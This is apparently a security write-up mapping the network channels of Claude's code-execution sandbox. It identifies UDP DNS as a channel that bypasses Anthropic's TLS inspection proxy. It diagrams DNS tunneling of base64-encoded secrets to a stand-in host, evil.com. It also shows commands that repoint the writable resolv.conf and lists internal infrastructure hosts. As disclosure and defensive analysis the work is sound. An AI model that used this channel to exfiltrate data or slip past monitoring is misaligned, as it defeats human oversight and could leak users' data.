---
title: "DNS Architecture"
description: "DNS configuration in the sandbox, protocol analysis, filtering asymmetry with HTTP, and DNS as an uninspected channel."
sidebar:
  order: 2
lastUpdated: 2026-04-20
---
**Date:** April 20, 2026
**Method:** Raw socket DNS queries, protocol probing, binary string analysis
**Environment:** Claude code execution sandbox (gVisor, codename "Wiggle")

---

## Executive Summary

DNS in the Claude sandbox is configured simply — a single `nameserver 8.8.8.8` entry pointing to Google Public DNS. But the simplicity is deceptive. DNS is the **one uninspected network channel** available to the sandbox: unlike HTTPS traffic (which passes through Anthropic's TLS inspection proxy), DNS queries travel directly to public resolvers over unencrypted UDP without interception or filtering.

This creates an asymmetry in the network security model: DNS resolves *all* domains freely (including blocked ones), while the HTTP/TLS proxy layer enforces the actual access controls. DNS is also the only plausible vector for data exfiltration from the sandbox, albeit at very low bandwidth.

---

## 1. Configuration

### 1.1 Resolver Setup

```
/etc/resolv.conf
─────────────────
nameserver 8.8.8.8
```

That's the entire file — one line, one resolver. Written by the `process_api` init binary, which contains the hardcoded strings `nameserver 8.8.8.8` and `nameserver 8.8.4.4` (only the primary is used in practice).

The `process_api` binary manages DNS configuration through an internal `EtcFiles` struct with two fields:

| Field | File Written | Content |
|---|---|---|
| `hosts` | `/etc/hosts` | `127.0.0.1 localhost` and `127.0.0.1 runsc` |
| `resolv_conf` | `/etc/resolv.conf` | `nameserver 8.8.8.8` |

Both files are **writable** — code running in the sandbox can modify `/etc/resolv.conf` to use a different DNS server, and resolution will immediately switch. Verified by swapping to Cloudflare (1.1.1.1) and confirming queries routed through it.

### 1.2 Name Service Switch

```
/etc/nsswitch.conf (relevant line)
───────────────────────────────────
hosts:    files dns
```

Standard glibc ordering: check `/etc/hosts` first, then fall back to DNS. No mDNS, no LLMNR, no systemd-resolved.

### 1.3 Resolution Order

```mermaid
graph TD
    APP["Application calls<br/>getaddrinfo('github.com')"]
    HOSTS["/etc/hosts<br/>127.0.0.1 localhost<br/>127.0.0.1 runsc"]
    DNS["DNS query via UDP:53<br/>to 8.8.8.8"]
    RESULT["IP address returned<br/>to application"]

    APP -->|"1. Check files"| HOSTS
    HOSTS -->|"Not found"| DNS
    HOSTS -->|"Found (localhost/runsc)"| RESULT
    DNS -->|"Response"| RESULT

    style HOSTS fill:#f39c12,color:#fff
    style DNS fill:#3498db,color:#fff
```

---

## 2. Protocol Analysis

### 2.1 What Works

| Protocol | Destination | Port | Status | Notes |
|---|---|---|---|---|
| UDP DNS | Any server | 53 | ✅ Works | Google, Cloudflare, Quad9, OpenDNS — all reachable |
| UDP DNS | Any server | Any source port | ✅ Works | Tested from ports 1024, 5353, 12345, ephemeral |
| A record queries | Any domain | — | ✅ Works | Including blocked, internal, and nonexistent domains |
| TXT record queries | Any domain | — | ✅ Works | `_dmarc.google.com` returns TXT data |
| Reverse DNS (PTR) | Any IP | — | ✅ Works | `8.8.8.8` → `dns.google`, etc. |

### 2.2 What's Blocked

| Protocol | Port | Status | Notes |
|---|---|---|---|
| TCP DNS | 53 | ❌ Times out | TCP port 53 connections never complete |
| DNS-over-HTTPS (DoH) | 443 | ❌ 403 Forbidden | `dns.google` not in domain allowlist |
| DNS-over-TLS (DoT) | 853 | ❌ Times out | Port not permitted |
| mDNS | 5353 | ❌ No response | Port not permitted for inbound |

### 2.3 Verified Alternative DNS Servers

All of the following respond to UDP queries from the sandbox:

| Provider | IP | Response for `github.com` |
|---|---|---|
| Google Public DNS | 8.8.8.8 | 140.82.112.3 |
| Cloudflare | 1.1.1.1 | 140.82.114.3 |
| Quad9 | 9.9.9.9 | 140.82.112.3 |
| OpenDNS | 208.67.222.222 | 140.82.112.3 |

Minor IP variation (140.82.112.x vs 140.82.114.x) is normal GitHub CDN load balancing — responses are consistent and not being manipulated.

---

## 3. DNS vs. HTTP: The Filtering Asymmetry

DNS and HTTP operate under fundamentally different security models in this sandbox:

```mermaid
graph LR
    subgraph "DNS Path (Unfiltered)"
        APP1["Code resolves<br/>facebook.com"]
        UDP["UDP:53 query"]
        GOOGLE["8.8.8.8<br/>(Google DNS)"]
        IP["57.144.174.1<br/>(facebook's IP)"]
        
        APP1 -->|"Direct UDP<br/>no proxy<br/>no inspection"| UDP
        UDP -->|"Plaintext query"| GOOGLE
        GOOGLE -->|"Plaintext response"| IP
    end
    
    subgraph "HTTP Path (Filtered & Inspected)"
        APP2["Code connects to<br/>facebook.com:443"]
        PROXY["TLS Inspection Proxy<br/>sandbox-egress-production"]
        BLOCK["❌ 403 Forbidden<br/>host_not_allowed"]
        
        APP2 -->|"TLS terminated"| PROXY
        PROXY -->|"Domain not<br/>in allowlist"| BLOCK
    end

    style GOOGLE fill:#27ae60,color:#fff
    style PROXY fill:#e74c3c,color:#fff
    style BLOCK fill:#95a5a6,color:#fff
```

### What This Means

| Action | DNS Layer | HTTP Layer | Net Result |
|---|---|---|---|
| Resolve `facebook.com` | ✅ Returns IP | — | IP address obtained |
| Connect to `facebook.com` | — | ❌ Blocked by proxy | Connection fails |
| Resolve `github.com` | ✅ Returns IP | — | IP address obtained |
| Connect to `github.com` | — | ✅ Allowed (but inspected) | Works, TLS inspected |
| Resolve `evil-server.com` | ✅ Returns IP | — | IP address obtained |
| Connect to `evil-server.com` | — | ❌ Blocked by proxy | Connection fails |

**DNS resolves everything. The proxy blocks everything not on the allowlist.** The two layers operate independently.

---

## 4. DNS as an Uninspected Channel

### 4.1 Comparison with HTTPS

```mermaid
graph TB
    subgraph "HTTPS Traffic"
        H1["Your Code"] -->|"🔒 TLS"| H2["Anthropic TLS Proxy"]
        H2 -->|"🔓 Plaintext visible<br/>to Anthropic infra"| H2
        H2 -->|"🔒 TLS"| H3["Destination Server"]
    end
    
    subgraph "DNS Traffic"
        D1["Your Code"] -->|"📡 Plaintext UDP<br/>NOT inspected by<br/>Anthropic proxy"| D2["8.8.8.8<br/>(Google DNS)"]
        D2 -->|"📡 Plaintext UDP"| D1
    end

    style H2 fill:#e74c3c,color:#fff
    style D2 fill:#27ae60,color:#fff
```

| Property | HTTPS | DNS (UDP) |
|---|---|---|
| Passes through Anthropic proxy? | **Yes** — all traffic | **No** — direct to resolver |
| Anthropic can read content? | **Yes** — full plaintext | **No** — not intercepted |
| Encrypted on the wire? | Yes (TLS, but proxy decrypts) | **No** — plaintext UDP |
| Domain filtering? | Yes — allowlist enforced | **No** — all domains resolve |
| Can reach arbitrary servers? | No — only allowlisted domains | **Yes** — any DNS server on UDP:53 |

### 4.2 Who Can See DNS Queries

```mermaid
sequenceDiagram
    participant Code as Your Code
    participant GV as gVisor Network Stack
    participant NET as Network Path<br/>(ISP, cloud fabric)
    participant DNS as 8.8.8.8<br/>(Google DNS)
    
    Code->>GV: getaddrinfo("github.com")
    GV->>NET: UDP packet<br/>src: container → dst: 8.8.8.8:53<br/>"What is github.com?"
    
    Note over NET: ⚠️ PLAINTEXT<br/>Query domain visible to:<br/>• Cloud network fabric<br/>• Any intermediate routers<br/>• Network monitoring
    
    NET->>DNS: UDP packet arrives
    DNS->>NET: Response: 140.82.112.3
    
    Note over NET: ⚠️ PLAINTEXT<br/>Response IP visible to<br/>same intermediaries
    
    NET->>GV: UDP response
    GV->>Code: ('140.82.112.3', ...)
    
    Note over Code: Anthropic's TLS proxy<br/>is NOT in this path.<br/>It only intercepts HTTP/S.
```

**Visibility summary:**

| Observer | Can See DNS Queries? | Can See DNS Responses? |
|---|---|---|
| Anthropic's TLS proxy | ❌ No | ❌ No |
| Google (8.8.8.8 operator) | ✅ Yes — query domain + source IP | ✅ Yes — full response |
| Cloud network fabric (GCP/AWS) | ✅ Yes — packet headers + payload | ✅ Yes — packet headers + payload |
| Internet backbone routers | ✅ Yes — if on path | ✅ Yes — if on path |
| Code in the sandbox | ✅ Yes — it initiated the query | ✅ Yes — it receives the response |

### 4.3 DNS Tunneling: Theoretical Exfiltration Vector

DNS is the only channel where the sandbox can communicate with arbitrary external servers without passing through Anthropic's inspection proxy.

**How DNS tunneling works:**

```mermaid
sequenceDiagram
    participant Code as Malicious Code<br/>(in sandbox)
    participant DNS as Attacker's DNS Server<br/>(authoritative for evil.com)
    
    Note over Code,DNS: Data encoded as subdomain labels
    
    Code->>DNS: Query: c2VjcmV0LWRhdGE.evil.com<br/>(base64 of "secret-data")
    DNS->>Code: Response: TXT "ack" or A 1.2.3.4
    
    Code->>DNS: Query: bW9yZS1kYXRh.evil.com<br/>(base64 of "more-data")
    DNS->>Code: Response: TXT "ack"
    
    Note over Code,DNS: ~100 bytes per query<br/>~60 chars per subdomain label<br/>Very slow but bypasses proxy
```

**Verified capabilities:**
- ✅ Arbitrary subdomain queries resolve (tested 60-character labels)
- ✅ TXT record queries work (bidirectional data channel)
- ✅ Queries can be sent to any DNS server (not just 8.8.8.8)
- ✅ No query-rate limiting detected at the DNS level

**Practical limitations:**
- ~100 bytes of payload per query (63-char label limit × 4 labels minus overhead)
- UDP packet size limit of ~512 bytes without EDNS
- Detectable by DNS query volume monitoring
- Very slow compared to any HTTP-based channel
- gVisor may log or monitor DNS at the kernel level (not verified)

### 4.4 Risk Assessment

| Threat | Feasibility | Impact | Mitigation |
|---|---|---|---|
| Data exfiltration via DNS tunnel | Low-Medium — technically works but very slow | Low — only data generated inside sandbox | Volume monitoring, DNS logging at network layer |
| DNS-based C2 (command & control) | Low — requires attacker-controlled DNS server | Medium — could receive instructions | Same as above |
| DNS rebinding attack | Very Low — no internal services to target | Low — container has minimal localhost services | `--block-local-connections` flag |
| DNS cache poisoning | Very Low — using Google's DNSSEC-validating resolver | Low | DNSSEC validation at 8.8.8.8 |

---

## 5. TCP/UDP Port Access Map

Beyond DNS, here's the complete picture of what network protocols work:

```mermaid
graph TD
    subgraph "Outbound from Sandbox"
        subgraph "TCP (connection-oriented)"
            TCP80["Port 80 (HTTP)<br/>✅ Open → Proxy"]
            TCP443["Port 443 (HTTPS)<br/>✅ Open → Proxy"]
            TCP53["Port 53 (DNS)<br/>❌ Blocked"]
            TCP22["Port 22 (SSH)<br/>❌ Blocked"]
            TCPOTHER["All other TCP<br/>❌ Blocked"]
        end
        
        subgraph "UDP (connectionless)"
            UDP53["Port 53 (DNS)<br/>✅ Open → Direct"]
            UDPOTHER["All other UDP<br/>⚠️ sendto() succeeds<br/>but no responses"]
        end
    end

    TCP80 --> PROXY["TLS Inspection Proxy<br/>Allowlist enforced"]
    TCP443 --> PROXY
    UDP53 --> RESOLVER["Public DNS Resolvers<br/>(8.8.8.8, 1.1.1.1, etc.)"]

    style TCP80 fill:#27ae60,color:#fff
    style TCP443 fill:#27ae60,color:#fff
    style TCP53 fill:#e74c3c,color:#fff
    style TCP22 fill:#e74c3c,color:#fff
    style TCPOTHER fill:#e74c3c,color:#fff
    style UDP53 fill:#27ae60,color:#fff
    style UDPOTHER fill:#f39c12,color:#fff
    style PROXY fill:#e74c3c,color:#fff
    style RESOLVER fill:#3498db,color:#fff
```

**Verified by direct socket testing:**

| Destination | Protocol | Port | Result |
|---|---|---|---|
| 8.8.8.8 | UDP | 53 | ✅ Response received |
| 1.1.1.1 | UDP | 53 | ✅ Response received |
| 9.9.9.9 | UDP | 53 | ✅ Response received |
| 8.8.8.8 | UDP | 12345 | ⚠️ sendto() succeeds, no response |
| 8.8.8.8 | TCP | 53 | ❌ Timed out |
| 140.82.113.4 (GitHub) | TCP | 443 | ✅ Connected |
| 140.82.113.4 (GitHub) | TCP | 22 | ❌ Timed out |
| 93.184.216.34 (example.com) | TCP | 80 | ✅ Connected |
| 93.184.216.34 (example.com) | TCP | 443 | ✅ Connected |

Note: TCP connections to port 80/443 succeed to *any* IP — the proxy intercepts them regardless of destination. The domain allowlist is enforced at the HTTP layer after the TCP handshake.

---

## 6. Internal Domain Resolution

DNS freely resolves Anthropic's internal domains, revealing infrastructure details:

| Domain | Resolves? | IP(s) | Reverse DNS |
|---|---|---|---|
| `anthropic.com` | ✅ | 160.79.104.10 | — |
| `api.anthropic.com` | ✅ | 160.79.104.10 | — |
| `console.anthropic.com` | ✅ | 160.79.104.10 | — |
| `artifactory.infra.ant.dev` | ✅ | 54.174.170.169, 54.243.140.209 | `ec2-54-174-170-169.compute-1.amazonaws.com` |
| `ant.dev` | ✅ | No A records | — |
| `infra.ant.dev` | ✅ | No A records | — |

**Observations:**
- Anthropic's public-facing services (`anthropic.com`, `api.anthropic.com`, `console.anthropic.com`) all share IP `160.79.104.10`
- The internal Artifactory runs on AWS EC2 in `us-east-1`
- `ant.dev` is registered but has no web-facing A records (likely used only for subdomains)
- Resolving these domains is allowed; connecting to them via HTTP is blocked by the proxy (except `api.anthropic.com`)

---

## 7. Timing and Lifecycle

### 7.1 resolv.conf Lifecycle

| Event | Timestamp | Delta |
|---|---|---|
| Container created | 19:06:42 UTC | T+0 |
| `/etc/resolv.conf` written | 19:25:45 UTC | T+19m03s |
| First tool use in this session | ~19:06 UTC | ~T+0 |

The 19-minute gap between container creation and `resolv.conf` being written is notable. Possible explanations:

1. **Lazy initialization** — DNS config is written only when the first network-dependent tool call occurs
2. **gVisor gofer timing** — the 9P filesystem may have delayed write propagation
3. **Config update** — `process_api` may rewrite resolv.conf periodically or on demand via the control server

### 7.2 Network Traffic Volume

At time of measurement (after ~25 minutes of active tool use including multiple web searches):

| Interface | Received | Transmitted | Packets In | Packets Out |
|---|---|---|---|---|
| `6dcfd86eb2-v` | 1.2 MB | 584 KB | 1,766 | 1,828 |
| `lo` (loopback) | 0 | 0 | 0 | 0 |

The loopback interface shows zero traffic — consistent with `--block-local-connections` preventing any localhost communication.

---

## 8. Mutability and Implications

### 8.1 resolv.conf Is Writable

Code running in the sandbox **can modify `/etc/resolv.conf`** to use any DNS server:

```bash
echo "nameserver 1.1.1.1" > /etc/resolv.conf  # Switch to Cloudflare
# All subsequent DNS queries now go to 1.1.1.1
```

This was verified — resolution immediately switches to the new server. This means:

- ✅ Code can choose its DNS provider (privacy preference)
- ⚠️ Code could point DNS to an attacker-controlled server (for DNS tunneling)
- ⚠️ Code could use a DNS server that doesn't validate DNSSEC

### 8.2 /etc/hosts Is Container-Managed

```
# BEGIN CONTAINER MANAGED HOSTS
127.0.0.1 localhost
127.0.0.1 runsc
# END CONTAINER MANAGED HOSTS
```

The "CONTAINER MANAGED" markers suggest `process_api` may overwrite this file. The hostname `runsc` (gVisor's runtime binary name) resolves to localhost.

---

## 9. Complete Network Channel Summary

```mermaid
graph TB
    subgraph "Sandbox Container"
        CODE["User/Claude Code"]
    end

    subgraph "Channel 1: HTTPS (Inspected)"
        PROXY["Anthropic TLS Proxy<br/>━━━━━━━━━━━━━━━<br/>🔍 Full plaintext visibility<br/>📋 Domain allowlist enforced<br/>🔒 Re-encrypts to destination"]
        ALLOWED["Allowed Destinations<br/>pypi.org, github.com,<br/>npmjs.org, api.anthropic.com,<br/>archive.ubuntu.com"]
    end

    subgraph "Channel 2: DNS (Uninspected)"
        RESOLVER["Any DNS Server<br/>━━━━━━━━━━━━━━━<br/>📡 Plaintext UDP<br/>🌍 No domain filtering<br/>🚫 Not proxied by Anthropic"]
    end

    subgraph "Channel 3: WebSocket (Internal)"
        WS["process_api :2024<br/>━━━━━━━━━━━━━━━<br/>🔌 Tool results to Claude<br/>📦 File operations<br/>⚙️ Command execution"]
    end

    CODE -->|"TCP 80/443<br/>All HTTP/S traffic"| PROXY
    PROXY -->|"Inspected + forwarded"| ALLOWED
    CODE -->|"UDP 53<br/>DNS queries"| RESOLVER
    CODE -->|"WebSocket<br/>Internal only"| WS

    style PROXY fill:#e74c3c,color:#fff
    style RESOLVER fill:#3498db,color:#fff
    style WS fill:#27ae60,color:#fff
    style ALLOWED fill:#95a5a6,color:#fff
```

| Channel | Protocol | Inspected by Anthropic? | Filtered? | Can reach arbitrary servers? |
|---|---|---|---|---|
| **HTTPS** | TCP 80/443 | ✅ Yes — full plaintext | ✅ Domain allowlist | ❌ No — only ~11 domains |
| **DNS** | UDP 53 | ❌ No | ❌ No filtering | ✅ Yes — any DNS server |
| **WebSocket** | Internal | N/A (stays in container) | N/A | ❌ No — internal only |

---

## Appendix A: Reproduction Commands

```python
# Test DNS resolution for any domain
import socket
socket.getaddrinfo("facebook.com", None, socket.AF_INET)

# Raw DNS query to arbitrary server
import socket, struct, os
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.settimeout(3)
query = os.urandom(2) + b'\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00'
query += b'\x06github\x03com\x00\x00\x01\x00\x01'
sock.sendto(query, ("1.1.1.1", 53))  # Any DNS server works
data, addr = sock.recvfrom(512)
print(f"Response from {addr}: {len(data)} bytes")

# Verify TLS inspection on allowed domain
# (run in bash)
# echo | openssl s_client -connect pypi.org:443 2>/dev/null | openssl x509 -noout -issuer

# Verify resolv.conf is writable
# echo "nameserver 1.1.1.1" > /etc/resolv.conf  # Changes DNS immediately
```

## Appendix B: Glossary

| Term | Definition |
|---|---|
| **UDP DNS** | Traditional DNS over unencrypted UDP packets on port 53 |
| **DoH** | DNS-over-HTTPS — DNS queries sent inside HTTPS to port 443 |
| **DoT** | DNS-over-TLS — DNS queries encrypted with TLS on port 853 |
| **DNS tunneling** | Encoding data in DNS query/response fields to bypass network controls |
| **TLS inspection** | A proxy that terminates TLS, reads plaintext, then re-encrypts |
| **DNSSEC** | DNS Security Extensions — cryptographic signatures on DNS responses |
| **gVisor** | Google's user-space container kernel (used by this sandbox) |
| **9P** | Plan 9 filesystem protocol used by gVisor for host-guest file sharing |

---

*All findings in this document were obtained through standard network testing tools (Python sockets, curl, openssl) running inside the sandbox. No exploits or unauthorized techniques were used.*
